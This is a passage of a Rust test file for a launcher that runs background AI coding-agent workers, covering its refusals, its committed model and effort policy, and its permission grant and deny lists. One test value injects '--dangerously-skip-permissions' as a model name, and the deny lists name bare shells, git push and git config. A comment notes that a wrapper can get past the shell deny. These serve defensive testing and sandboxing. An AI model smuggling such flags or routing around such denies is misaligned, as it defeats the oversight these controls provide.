        "    cat \"$S/sessions.json\"; [ ! -e \"$S/vanish\" ] || echo '[]' > \"$S/sessions.json\"\n",
        "    [ ! -e \"$S/swap\" ] || { jq 'map(if .status == \"busy\" then .id = \"new0\" | .sessionId = \"new0-x\" | .status = \"idle\" else . end)' \"$S/sessions.json\" > \"$S/s.tmp\" && mv \"$S/s.tmp\" \"$S/sessions.json\"; }\n",
        "    [ ! -e \"$S/settle\" ] || { jq 'map(.status = \"idle\")' \"$S/sessions.json\" > \"$S/s.tmp\" && mv \"$S/s.tmp\" \"$S/sessions.json\"; }\n",
        "    [ ! -e \"$S/after-agents\" ] || { sh \"$S/after-agents\"; rm -f \"$S/after-agents\"; }; exit 0;;\n",
        "  stop) jq --arg i \"$2\" 'map(select(.id != $i))' \"$S/sessions.json\" > \"$S/s.tmp\" && mv \"$S/s.tmp\" \"$S/sessions.json\"; echo \"stopped $2\"; exit 0;;\n",
        "  rm) echo \"removed $2\"; exit 0;;\n",
        "esac\n",
        "[ ! -e \"$S/refuse\" ] || { cat \"$S/refuse\"; exit 1; }\n",
        "name= rs=\nwhile [ $# -gt 0 ]; do case \"$1\" in -n) name=$2;; --resume) rs=$2;; esac; shift; done\n",
        "sid=${rs:-$(uuidgen | tr A-F a-f)}\n",
        "id=${sid%%-*}\n",
        "[ -e \"$S/unlisted\" ] || { jq --arg n \"$name\" --arg i \"$id\" --arg s \"$sid\" --arg c \"$PWD\" '. + [{pid: 1, id: $i, cwd: $c, kind: \"background\", sessionId: $s, name: $n, status: \"idle\", state: \"done\"}]' \"$S/sessions.json\" > \"$S/s.tmp\" && mv \"$S/s.tmp\" \"$S/sessions.json\"; }\n",
        "echo \"backgrounded · $id · $name\"\n"
    )).unwrap();
    std::fs::set_permissions(stub, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
}

/// `router-watch.sh` sleeps once per poll; this `<base>/shim/sleep` counts the polls in
/// $STEP_DIR/polls (its argument, one per line, in $STEP_DIR/sleeps) and blocks poll n until the test
/// creates $STEP_DIR/go-n, so each poll judges a state the test has set. It ends with its caller, with the
/// test process, or once the test has stopped its watch ($STEP_DIR/stopped, `stop_shims`): a watch killed
/// before the shim read $PPID leaves it a parent that is still alive, an adopter (E-TESTOPT epic review
/// round 1). It appends its pid to $STEP_DIR/pids as it starts and, as its last act, to $STEP_DIR/exited.
fn sleep_shim(base: &Path) {
    std::fs::create_dir_all(base.join("shim")).unwrap();
    std::fs::write(
        base.join("shim/sleep"),
        concat!(
            "#!/bin/sh\necho $$ >> \"$STEP_DIR/pids\"\necho \"$1\" >> \"$STEP_DIR/sleeps\"\nn=$(( $(cat \"$STEP_DIR/polls\" 2>/dev/null || echo 0) + 1 ))\n",
            "echo \"$n\" > \"$STEP_DIR/polls.tmp\" && mv \"$STEP_DIR/polls.tmp\" \"$STEP_DIR/polls\"\n",
            "while [ ! -e \"$STEP_DIR/go-$n\" ] && [ ! -e \"$STEP_DIR/stopped\" ] && kill -0 \"$STUB_OWNER\" 2>/dev/null && kill -0 \"$PPID\" 2>/dev/null; do /bin/sleep 0.02; done\n",
            "echo $$ >> \"$STEP_DIR/exited\"\n"
        ),
    )
    .unwrap();
    std::fs::set_permissions(base.join("shim/sleep"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
}

/// The fixture keys of the launcher's and the watcher's templates.
const LAUNCHER: &str = "router launcher";
const WATCHER: &str = "router watcher";

/// A repo whose main checkout holds the launcher, the worker persona and an `epic/E-X` branch, two
/// linked worktrees and the stub claude. A copy of a template built once per run (E-TESTOPT.W4); the
/// worktrees' links name the copy.
fn launcher() -> Launcher {
    let d = common::fixture(LAUNCHER, build_launcher);
    let base = d.path().canonicalize().unwrap();
    let main = base.join("main");
    Launcher { main, wt: base.join("wt"), wt2: base.join("wt2"), stub: base.join("claude"), state: base.join("state"), _d: d }
}

fn build_launcher(base: &Path) {
    let base = base.canonicalize().unwrap();
    let main = base.join("main");
    std::fs::create_dir_all(main.join("scripts")).unwrap();
    std::fs::create_dir_all(main.join(".router/briefs")).unwrap();
    std::fs::copy(root().join("scripts/router-worker.sh"), main.join("scripts/router-worker.sh")).unwrap();
    std::fs::copy(root().join("scripts/router-guard.jq"), main.join("scripts/router-guard.jq")).unwrap();
    std::fs::copy(root().join("scripts/router-file-guard.sh"), main.join("scripts/router-file-guard.sh")).unwrap();
    std::fs::copy(root().join("scripts/router-app.sh"), main.join("scripts/router-app.sh")).unwrap();
    std::fs::write(main.join(".gitignore"), ".router/\n/target/\napp/node_modules\n").unwrap();
    std::fs::create_dir_all(main.join(".claude/agents")).unwrap();
    std::fs::write(main.join(".claude/agents/worker.md"), "---\nname: worker\n---\nworker\n").unwrap();
    std::fs::write(main.join(".router/briefs/b.md"), "do the thing\n").unwrap();
    std::fs::create_dir_all(main.join(".keel")).unwrap();
    std::fs::copy(root().join(".keel/config.toml"), main.join(".keel/config.toml")).unwrap();
    git(&main, &["init", "-q", "-b", "main"]);
    git(&main, &["add", "."]);
    git(&main, &["commit", "-qm", "base"]);
    git(&main, &["branch", "epic/E-X"]);
    git(&main, &["worktree", "add", "-q", "../wt", "-b", "w"]);
    git(&main, &["worktree", "add", "-q", "../wt2", "-b", "w2"]);
    let stub = base.join("claude");
    stub_claude(&stub);
    let state = base.join("state");
    std::fs::create_dir_all(&state).unwrap();
}

/// E-TESTOPT.W4: each test owns its launcher and its watcher. No file of a copy names the template
/// (the worktrees' links, the watcher's origin), and a commit in one copy reaches no other.
#[test]
fn each_fixture_copy_is_independent_of_its_template_and_its_siblings() {
    let (a, b) = (launcher(), launcher());
    let t = common::template(LAUNCHER, |_| unreachable!("built above"));
    assert!(common::files_naming(a._d.path(), &common::rewrites(&[(t.clone(), t.clone())])).is_empty());
    common::assert_independent(&t.join("main"), &a.main, &b.main);
    let listed = String::from_utf8(git(&a.main, &["worktree", "list", "--porcelain"]).stdout).unwrap();
    let trees: Vec<&str> = listed.lines().filter_map(|l| l.strip_prefix("worktree ")).collect();
    assert_eq!(trees, [a.main.to_str().unwrap(), a.wt.to_str().unwrap(), a.wt2.to_str().unwrap()], "{listed}");
    let top = String::from_utf8(git(&a.wt, &["rev-parse", "--show-toplevel"]).stdout).unwrap();
    assert_eq!(top.trim(), a.wt.to_str().unwrap());
    assert!(git(&a.wt, &["status", "--porcelain"]).status.success());

    let (c, d) = (watcher(), watcher());
    let t = common::template(WATCHER, |_| unreachable!("built above"));
    assert!(common::files_naming(c._d.path(), &common::rewrites(&[(t.clone(), t.clone())])).is_empty());
    let origin = String::from_utf8(git(&c.main, &["remote", "get-url", "origin"]).stdout).unwrap();
    assert_eq!(origin.trim(), c.base.join("origin.git").to_str().unwrap());
    common::assert_independent(&t.join("main"), &c.main, &d.main);
}

impl Launcher {
    fn run(&self, args: &[&str]) -> (bool, String) {
        self.run_env(args, &[])
    }

    /// Every run gets the fixture's own TMPDIR (E-CHECKFAST.W4, G): the caller's may hold the real
    /// pnpm seed store, which a worktree add would clone into a home no test reclaims. A test that
    /// passes its own TMPDIR in `env` keeps it.
    fn cmd(&self, args: &[&str], env: &[(&str, &str)]) -> Command {
        let tmp = self.state.join("tmp");
        std::fs::create_dir_all(&tmp).unwrap();
        let mut c = common::cmd("sh");
        c.arg("scripts/router-worker.sh")
            .args(args)
            .current_dir(&self.main)
            .env("ROUTER_CLAUDE", &self.stub)
            .env("STUB_STATE", &self.state)
            .env("HOME", self.state.join("home"))
            .env("XDG_CONFIG_HOME", self.state.join("home/.config"))
            .env("TMPDIR", tmp)
            .envs(env.iter().copied());
        c
    }

    fn run_env(&self, args: &[&str], env: &[(&str, &str)]) -> (bool, String) {
        let o = self.cmd(args, env).output().unwrap();
        (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
    }

    /// Commit `config` as the main checkout's .keel/config.toml (None: remove it), the HEAD the launcher reads.
    fn commit_config(&self, config: Option<&str>) {
        let f = self.main.join(".keel/config.toml");
        match config {
            Some(c) => std::fs::write(&f, c).unwrap(),
            None => std::fs::remove_file(&f).unwrap(),
        }
        git(&self.main, &["add", "-A", ".keel"]);
        git(&self.main, &["commit", "-qm", "config"]);
    }

    /// The router closes an idle worker.
    fn stop(&self, name: &str) {
        let (ok, out) = self.run(&["stop", name]);
        assert!(ok && out.starts_with(&format!("STOPPED name={name} ")), "{out}");
    }

    /// How many sessions the launcher started under `name`.
    fn starts(&self, name: &str) -> usize {
        calls(&self.state).iter().filter(|(_, a)| a.first().map(String::as_str) == Some("--bg") && a.windows(2).any(|w| w[0] == "-n" && w[1] == name)).count()
    }

    /// PATH with an instant `sleep` first, so the launcher's bounded polls run without waiting.
    fn fast_path(&self) -> String {
        let shim = self.state.join("shim");
        std::fs::create_dir_all(&shim).unwrap();
        std::fs::write(shim.join("sleep"), "#!/bin/sh\n:\n").unwrap();
        std::fs::set_permissions(shim.join("sleep"), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
        common::path_with(shim)
    }

    fn sessions(&self) -> Vec<serde_json::Value> {
        serde_json::from_str(&std::fs::read_to_string(self.state.join("sessions.json")).unwrap()).unwrap()
    }

    fn set_sessions(&self, rows: &[serde_json::Value]) {
        std::fs::write(self.state.join("sessions.json"), serde_json::to_string(rows).unwrap()).unwrap();
    }
}

/// Every call the stub recorded under `state`: its working directory and its argv.
fn calls(state: &Path) -> Vec<(String, Vec<String>)> {
    std::fs::read_to_string(state.join("calls"))
        .unwrap_or_default()
        .lines()
        .map(|l| {
            let (dir, argv) = l.split_once(" [").unwrap();
            (dir.to_string(), argv.trim_end_matches(']').split("][").map(String::from).collect())
        })
        .collect()
}

fn field<'a>(out: &'a str, k: &str) -> &'a str {
    out.split_whitespace().find_map(|w| w.strip_prefix(k)).unwrap_or_else(|| panic!("no {k} in {out}"))
}

/// The launcher's refusals (none had a test before the close review) and one live session per name
/// (E-ROUTER3.W10: any session the CLI lists under it, wherever it runs).
#[test]
fn launcher_refuses_unsafe_targets_and_runs_one_worker_per_name() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    let wt2 = l.wt2.to_str().unwrap();
    let main = l.main.to_str().unwrap();
    let brief = ".router/briefs/b.md";
    for (args, why) in [
        (vec!["spawn", "n", main, brief, "opus"], "may not run in"),
        (vec!["spawn", "n", "/tmp", brief, "opus"], "not a registered worktree"),
        (vec!["spawn", "-n", wt, brief, "opus"], "bad name"),
        (vec!["spawn", "n", wt, brief, "gpt"], "model must be opus ([router] worker_model in .keel/config.toml)"),
        (vec!["spawn", "n", wt, brief, "sonnet"], "model must be opus ([router] worker_model in .keel/config.toml)"),
        (vec!["spawn", "n", wt, brief, "haiku"], "model must be opus ([router] worker_model in .keel/config.toml)"),
        (vec!["spawn", "n", wt, brief, "fable"], "model must be opus ([router] worker_model in .keel/config.toml)"),
        (vec!["spawn", "n", wt, "scripts/router-worker.sh", "opus"], "file must be a .md under"),
    ] {
        let (ok, out) = l.run(&args);
        assert!(!ok && out.contains(why), "{args:?} not refused for {why}: {out}");
    }
    std::os::unix::fs::symlink(l.main.join(".router/briefs/b.md"), l.main.join(".router/briefs/s.md")).unwrap();
    let (ok, out) = l.run(&["spawn", "n", wt, ".router/briefs/s.md", "opus"]);
    assert!(!ok && out.contains("symlinks refused"), "{out}");

    let (ok, out) = l.run(&["spawn", "n", wt, brief, "opus"]);
    assert!(ok && out.starts_with("RUNNING"), "{out}");
    let copy = field(&out, "brief=").to_string();
    assert!(copy.starts_with(wt) && std::fs::read_to_string(&copy).unwrap() == "do the thing\n", "{out}");

    // a second run under a live name is refused
    let (ok, out) = l.run(&["spawn", "n", wt2, brief, "opus"]);
    assert!(!ok && out.contains("still running"), "{out}");
    l.stop("n");

    // any listed session holds its name, whatever its directory or kind: SendMessage addresses by name
    let elsewhere = serde_json::json!({"id": "e1", "sessionId": "e1", "name": "n", "cwd": "/elsewhere", "kind": "interactive", "status": "busy"});
    l.set_sessions(&[elsewhere]);
    let (ok, out) = l.run(&["spawn", "n", wt, brief, "opus"]);
    assert!(!ok && out.contains("still running"), "{out}");
    l.set_sessions(&[]);

    // E-SEED2.W7 (DEC-39): the policy is [router] in .keel/config.toml as committed at HEAD; anything
    // the launcher's narrow reader does not accept refuses the run and starts nothing
    let ok_policy = "[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n";
    let mut policy_refusals = vec![(None, "absent".to_string())];
    for (bad, what) in [
        ("code_paths = [\"src/\"]\n", "no [router]"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nplanner_effort = \"high\"\n", "missing worker_default_effort"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\n", "missing planner_effort"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"max\"\nplanner_effort = \"high\"\n", "default not in list"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"max\"\n", "planner not in list"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"ultracode\"]\nworker_default_effort = \"low\"\nplanner_effort = \"low\"\n", "unknown level"),
        ("[router]\nworker_model = opus\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n", "unquoted"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\" \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n", "list without comma"),
        (&format!("{ok_policy}worker_model = \"opus\"\n"), "repeated key"),
        (&format!("{ok_policy}worker_extra = \"x\"\n"), "unknown key"),
        (
            "[router]\nworker_model = \"opus\"\n[other]\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n",
            "key outside the section",
        ),
        (
            "[router]\nworker_model = \"opus\"\nworker_efforts = [\"low\", \"high\"]\n[other]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n",
            "key after another section",
        ),
        (&ok_policy.replace('\n', "\r\n"), "CRLF"),
        (&ok_policy.replace("worker_model = ", "worker_model\t=\t"), "tabs around ="),
        (&ok_policy.replace("\"opus\"", "'opus'"), "single quotes"),
        ("[router]\nworker_model = \"opus\"\nworker_efforts = []\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n", "empty array"),
        (&ok_policy.replace("\"high\"]", "\"high\",]"), "trailing comma"),
        (&ok_policy.replace("[\"low\", \"high\"]", "[\n  \"low\",\n  \"high\",\n]"), "multi-line array"),
        (&format!("{ok_policy}[router.x]\ny = 1\n"), "[router.x]"),
        (&format!("{ok_policy}[[router]]\n"), "[[router]]"),
        (&format!("{ok_policy}[ router ]\n"), "spaced header"),
        (&format!("{ok_policy}[\"router\"]\n"), "quoted header"),
        (&format!("  {ok_policy}"), "indented header"),
        (&format!("{ok_policy}  [router]\n"), "indented second header"),
        (&format!("{ok_policy}[router]\n"), "duplicate section"),
        (
            "[router]\nworker_model = \"opus\"\n[review]\nx = 1\n[router]\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n",
            "split section",
        ),
        (&ok_policy.replace("[router]\n", "[router]\t\n"), "trailing tab on header"),
        (&ok_policy.replace("[router]\n", "[router] \n"), "trailing space on header"),
        (&ok_policy.replace("\"opus\"", "\"--dangerously-skip-permissions\""), "model starting with -"),
        (&ok_policy.replace("\"opus\"", "\"4opus\""), "model starting with a digit"),
        (&ok_policy.replace("worker_default_effort = \"low\"", "worker_default_effort = \"-low\""), "effort starting with -"),
        ("[router]\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n", "missing worker_model"),
        (&ok_policy.replace("[router]\n", "[router]# c\n"), "no space before the header's comment"),
        (&format!("{ok_policy}\t[router]\n"), "tab-indented second header"),
        (&format!("{ok_policy}[\trouter]\n"), "tab inside a second header"),
        (&format!("{ok_policy}[router\t]\n"), "tab before a second header's ]"),
        (&ok_policy.replace("worker_model", "  worker_model"), "indented worker_model"),
        (&ok_policy.replace("worker_default_effort", "  worker_default_effort"), "indented worker_default_effort"),
        (&ok_policy.replace("worker_efforts", "  worker_efforts"), "indented worker_efforts"),
        (&ok_policy.replace("planner_effort", "  planner_effort"), "indented planner_effort"),
        (&ok_policy.replace("\"opus\"", "\"opus\" x"), "junk after worker_model"),
        (&ok_policy.replace("= \"low\"\n", "= \"low\" x\n"), "junk after worker_default_effort"),
        (&ok_policy.replace("planner_effort = \"high\"\n", "planner_effort = \"high\" x\n"), "junk after planner_effort"),
        (&ok_policy.replace("\"high\"]", "\"high\"] x"), "junk after worker_efforts"),
        (&ok_policy.replace("worker_model = ", "worker_model  =  "), "two spaces around = (model)"),
        (&ok_policy.replace("worker_default_effort = ", "worker_default_effort  =  "), "two spaces around = (default)"),
        (&ok_policy.replace("planner_effort = ", "planner_effort  =  "), "two spaces around = (planner)"),
        (&ok_policy.replace("worker_efforts = ", "worker_efforts  =  "), "two spaces around = (efforts)"),
        (&ok_policy.replace("worker_efforts = ", "worker_efforts= "), "no space before = (efforts)"),
        (&format!("{ok_policy}worker_default_effort = \"low\"\n"), "repeated worker_default_effort"),
        (&format!("{ok_policy}planner_effort = \"high\"\n"), "repeated planner_effort"),
        (&format!("{ok_policy}worker_efforts = [\"low\", \"high\"]\n"), "repeated worker_efforts"),
        (&ok_policy.replace("\"opus\"", "\"opus x\""), "model with a space"),
        (&ok_policy.replace("\"opus\"", "\"opUs\""), "model with a capital"),
        (&ok_policy.replace("= \"low\"\n", "= \"low high\"\n"), "default with a space"),
        (&ok_policy.replace("[\"low\", \"high\"]", "[\"low high\"]"), "list entry with a space"),
        (&ok_policy.replace("\"high\"]", "\"high low\"]"), "later list entry with a space"),
        (&ok_policy.replace("\"low\", \"high\"", "\"low\",  \"high\""), "two spaces after a comma"),
        (&ok_policy.replace("\"high\"]", "\"below\"]"), "level word below"),
        (&ok_policy.replace("\"high\"]", "\"highest\"]"), "level word highest"),
    ] {
        policy_refusals.push((Some(bad.to_string()), what.to_string()));
    }
    for (config, what) in policy_refusals {
        l.commit_config(config.as_deref());
        let (ok, out) = l.run(&["spawn", "q", wt, brief, "opus"]);
        assert!(
            !ok && out
                .contains("no worker policy: [router] worker_model / worker_efforts / worker_default_effort / planner_effort in .keel/config.toml at HEAD of"),
            "{what}: {out}"
        );
        assert_eq!(l.starts("q"), 0, "{what}: started a worker");
    }

    // an uncommitted edit, even staged, cannot widen the committed policy
    l.commit_config(Some("[router]   # comment\nworker_model = \"opus\"  # trailing\n\nworker_efforts = [\"low\", \"high\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n[next]\nx = 1\n"));
    std::fs::write(
        l.main.join(".keel/config.toml"),
        "[router]\nworker_model = \"sonnet\"\nworker_efforts = [\"max\"]\nworker_default_effort = \"max\"\nplanner_effort = \"max\"\n",
    )
    .unwrap();
    git(&l.main, &["add", ".keel"]);
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet"]);
    assert!(!ok && out.contains("model must be opus"), "{out}");
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "opus", "--effort", "max"]);
    assert!(!ok && out.contains("effort must be one of: low high"), "{out}");

    // the launcher enforces whatever the committed policy says; it hardcodes no model
    l.commit_config(Some("[router]\nworker_model = \"sonnet\"\nworker_efforts = [\"high\"]\nworker_default_effort = \"high\"\nplanner_effort = \"high\"\n"));
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "opus"]);
    assert!(!ok && out.contains("model must be sonnet ([router] worker_model"), "{out}");
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet"]);
    assert!(ok && out.contains(" effort=high "), "{out}");
    l.stop("q");

    // the accepted efforts are the committed list, not a built-in one: narrowed, low is refused;
    // widened, max is accepted
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet", "--effort", "low"]);
    assert!(!ok && out.contains("effort must be one of: high ("), "{out}");
    l.commit_config(Some(
        "[router]\nworker_model = \"sonnet\"\nworker_efforts = [\"high\", \"max\"]\nworker_default_effort = \"high\"\nplanner_effort = \"high\"\n",
    ));
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet", "--effort", "max"]);
    assert!(ok && out.contains(" effort=max "), "{out}");
    l.stop("q");
    assert_eq!(option(&worker_argv(&l.state, "q"), "--effort"), "max");

    // the worker's default is worker_default_effort, and a planner's is planner_effort, neither the
    // list's first entry, read from HEAD on a branch other than main
    git(&l.main, &["checkout", "-qb", "router"]);
    l.commit_config(Some(
        "[router]\nworker_model = \"sonnet\"\nworker_efforts = [\"high\", \"low\"]\nworker_default_effort = \"low\"\nplanner_effort = \"high\"\n",
    ));
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet"]);
    assert!(ok && out.contains(" effort=low "), "{out}");
    l.stop("q");
    assert_eq!(option(&worker_argv(&l.state, "q"), "--effort"), "low");
    let (ok, out) = l.run(&["spawn", "q", wt, brief, "sonnet", "--role", "planner"]);
    assert!(ok && out.contains(" effort=high "), "{out}");
    l.stop("q");
    assert_eq!(option(&worker_argv(&l.state, "q"), "--effort"), "high");

    // every level word is accepted when committed: low and xhigh, as the default and as --effort (review r5 V1)
    l.commit_config(Some(
        "[router]\nworker_model = \"sonnet\"\nworker_efforts = [\"low\", \"xhigh\"]\nworker_default_effort = \"low\"\nplanner_effort = \"xhigh\"\n",
    ));
    for (extra, effort) in [(vec![], "low"), (vec!["--effort", "xhigh"], "xhigh")] {
        let mut args = vec!["spawn", "q", wt, brief, "sonnet"];
        args.extend(&extra);
        let (ok, out) = l.run(&args);
        assert!(ok && out.contains(&format!(" effort={effort} ")), "{out}");
        l.stop("q");
        assert_eq!(option(&worker_argv(&l.state, "q"), "--effort"), effort);
    }

    // the reader's accepted edges in one policy: a tab before the header's comment, a dotted and
    // hyphenated model, trailing blanks after a value, a three-entry list, and indented or similarly
    // named headers that end the section
    l.commit_config(Some("[router]\t# c\nworker_model = \"opus-4.5\" \t\nworker_efforts = [\"low\", \"medium\", \"xhigh\"]\nworker_default_effort = \"low\"\nplanner_effort = \"medium\"\n\t[next]\nx = 1\n  [routers]\ny = 2\n"));
    for effort in ["low", "medium", "xhigh"] {
        let (ok, out) = l.run(&["spawn", "q", wt, brief, "opus-4.5", "--effort", effort]);
        assert!(ok && out.contains(&format!(" effort={effort} ")), "{out}");
        l.stop("q");
    }
    // an effort matches a whole list entry, never part of one
    for part in ["med", "igh", "low medium"] {
        let (ok, out) = l.run(&["spawn", "q", wt, brief, "opus-4.5", "--effort", part]);
        assert!(!ok && out.contains("effort must be one of: low medium xhigh ("), "{part}: {out}");
    }
}

/// DEC-39 (amended by E-WSANDBOX.W9, owner ruling 2026-11-26): one effort policy, a worker low and a
/// planner high, held in `[router]` and enforced by the launcher.
/// E-WMODE.W1 (DEC-37 amended): Keel's workers start in auto mode, and project-router says so.
#[test]
fn committed_worker_policy_is_low_for_a_worker_and_high_for_a_planner_in_auto_mode() {
    let config = std::fs::read_to_string(root().join(".keel/config.toml")).unwrap();
    let section: Vec<&str> =
        config.lines().skip_while(|l| !l.starts_with("[router]")).skip(1).take_while(|l| !l.starts_with('[')).filter(|l| !l.trim().is_empty()).collect();
    assert_eq!(
        section,
        [
            "worker_model = \"opus\"",
            "worker_efforts = [\"low\", \"high\"]",
            "worker_default_effort = \"low\"",
            "planner_effort = \"high\"",
            "worker_permission_mode = \"auto\"",
            "watchdog_model = \"haiku\"",
            "reuse_max_context_cold = 200000",
            "reuse_max_context_warm = 400000"
        ]
    );
    let project_router = std::fs::read_to_string(root().join(".claude/skills/project-router/SKILL.md")).unwrap();
    assert!(project_router.contains("`worker_permission_mode = \"auto\"`"), "project-router does not state the committed worker mode");
}

/// E-WSANDBOX.W9: the skills state the policy the launcher enforces - the project-router names Keel's
/// keys and the role, the generic keel-router names the two hosts' mapping - and no skill still calls
/// medium the worker default.
#[test]
fn one_effort_policy_is_stated_in_the_skills_as_the_launcher_enforces_it() {
    let read = |p: &str| std::fs::read_to_string(root().join(p)).unwrap();
    let project_router = read(".claude/skills/project-router/SKILL.md");
    for line in ["worker_efforts = [\"low\", \"high\"]", "worker_default_effort = \"low\"", "planner_effort = \"high\""] {
        assert!(project_router.contains(line), "project-router does not state {line}");
    }
    assert!(project_router.contains("--role worker|planner"), "project-router does not name the spawn role");

    let keel_router = read("skills/keel-router/SKILL.md");
    assert_eq!(keel_router, read(".claude/skills/keel-router/SKILL.md"), "the two keel-router copies differ");
    for host in ["planner", "worker_spawn", "`low`", "`high`", "always"] {
        assert!(keel_router.contains(host), "keel-router does not state {host}");
    }

    for doc in [".claude/skills/project-router/SKILL.md", "skills/keel-router/SKILL.md", ".claude/skills/keel-router/SKILL.md", ".claude/agents/worker.md"] {
        let text = read(doc).to_lowercase();
        for stale in ["--effort medium", "medium by default", "effort medium", "[\"medium\", \"high\"]"] {
            assert!(!text.contains(stale), "{doc} still names medium as the worker effort ({stale})");
        }
    }
}

/// E-WSANDBOX.W10: project-router states what the launcher now does - the pnpm env through --settings
/// (a background session gets no caller env), the pnpm grant (owner q2), the bare-shell deny (owner q1) -
/// and that the router itself is never a background session (owner q3).
#[test]
fn project_router_states_the_w10_launcher_and_the_interactive_router() {
    let s = std::fs::read_to_string(root().join(".claude/skills/project-router/SKILL.md")).unwrap();
    for said in [
        "pnpm_config_store_dir",
        "pnpm_config_virtual_store_dir",
        "pnpm_config_node_linker",
        "`--settings` `env` object",
        "`pnpm install|add|run|test`",
        "`sh`, `bash`, `zsh`",
        "never `claude --bg`",
        "no modules dir is named",
    ] {
        assert!(s.contains(said), "project-router does not state {said}");
    }
    assert!(!s.contains("pnpm_config_modules_dir"), "project-router still names the modules dir that redirects a command run outside app/");
}

/// E-ROUTER3.W4 (R3, DEC-48): in a self-clone with keel's hooks a plain commit touching a router security file is refused naming it,
/// while a trailer naming the committed roster's signer admits it.
#[test]
fn keels_router_security_files_are_rule_bearing() {
    let d = TempDir::new().unwrap();
    let c = d.path().join("c");
    common::self_clone(root(), &c);
    let roster = std::fs::read_to_string(c.join(".keel/mr-allowed")).unwrap();
    let (tier, rest) = roster.lines().find_map(|l| l.split_once(':')).expect("a committed signer");
    let owner = rest.split_whitespace().next().unwrap();

    let keel = Path::new(env!("CARGO_BIN_EXE_keel"));
    let path = common::path_with(keel.parent().unwrap());
    let run = |a: &[&str]| common::cmd("git").args(a).current_dir(&c).env("PATH", &path).envs(common::TESTER).output().unwrap();
    assert!(common::cmd(keel).args(["hooks", "install"]).current_dir(&c).output().unwrap().status.success());
    assert!(run(&["checkout", "-q", "-b", "wu/x/gate"]).status.success());
    // The clone's lint would build clippy from cold in the clone (most of this test's time): a setup
    // commit, outside the gate, makes it `true`; the rule-bearing check runs before any lint.
    let cfg = std::fs::read_to_string(c.join(".keel/config.toml")).unwrap();
    let cfg: String = cfg.lines().map(|l| if l.starts_with("lint = ") { "lint = \"true\"\n".to_string() } else { format!("{l}\n") }).collect();
    std::fs::write(c.join(".keel/config.toml"), cfg).unwrap();
    assert!(run(&["commit", "-qam", "setup: a lint that builds nothing", "--no-verify"]).status.success());
    // One commit for all of them (E-APPCHECK.W1: was two commits per file through the hook): a plain
    // commit is refused naming every file, and the reviewed one lands them all.
    let files = [
        "scripts/router-guard.jq",
        "scripts/router-worker.sh",
        "scripts/router-file-guard.sh",
        "scripts/router-watch.sh",
        "scripts/router-app.sh",
        "scripts/router-inbox.sh",
        "scripts/router-scratch.sh",
        "scripts/notify-owner.py",
        ".claude/agents/worker.md",
    ];
    for f in files {
        let body = std::fs::read_to_string(c.join(f)).unwrap();
        std::fs::write(c.join(f), format!("{body}\n")).unwrap();
        assert!(run(&["add", f]).status.success());
    }
    let o = run(&["commit", "-qm", "a plain change"]);
    let t = String::from_utf8_lossy(&o.stderr);
    assert!(!o.status.success(), "a plain change landed: {t}");
    for f in files {
        assert!(t.contains(f), "{f} is not named as rule-bearing: {t}");
    }
    let o = run(&["commit", "-qm", &format!("a reviewed change\n\nReviewed-By: {} {owner}", tier.trim())]);
    assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
}

const WORKER_GRANTS: [&str; 16] = [
    "cargo build",
    "cargo test",
    "cargo check",
    "cargo clippy",
    "cargo fmt",
    "keel preflight",
    "keel verify-doc",
    "keel verify-dod",
    "keel notes write",
    "keel lint",
    "keel check",
    // E-WSANDBOX.W4 (owner q5): the one scratch shape; two grant entries, `Bash(c)` and `Bash(c *)`
    "scripts/router-scratch.sh",
    // E-WSANDBOX.W10 (owner q2, 2026-11-28): the app's package steps run without a per-call review;
    // the sandbox still bounds their writes and hosts
    "pnpm install",
    "pnpm add",
    "pnpm run",
    "pnpm test",
];
/// Bare shells denied to every worker, each as `Bash(c)` alone (E-WSANDBOX.W10, owner q1): a pipe into
/// `sh` is refused at once with a reason; `sh -c` and `sh <script>` are not matched. Best effort - a
/// wrapper passes; the sandbox is the bound.
const WORKER_SHELL_DENIES: [&str; 3] = ["Bash(sh)", "Bash(bash)", "Bash(zsh)"];
/// Denied to every worker, each as `Bash(c)` and `Bash(c *)` (E-ROUTER3.W8, DEC-46).
const WORKER_DENIES: [&str; 26] = [
    "keel mr",
    "cargo run",
    "keel init",
    "keel hooks",
    "cargo install",
    "cargo publish",
    "cargo login",
    "git push",
    "git config",
    "git update-ref",
    "git symbolic-ref",
    "git stash",
    "git notes",
    "git switch",
    "git checkout",
    "git rebase",
    "git worktree add",
    "git worktree remove",
    "git worktree move",
    "git worktree prune",
    "git -C",
    "git --git-dir",
    "git --work-tree",
    "claude",
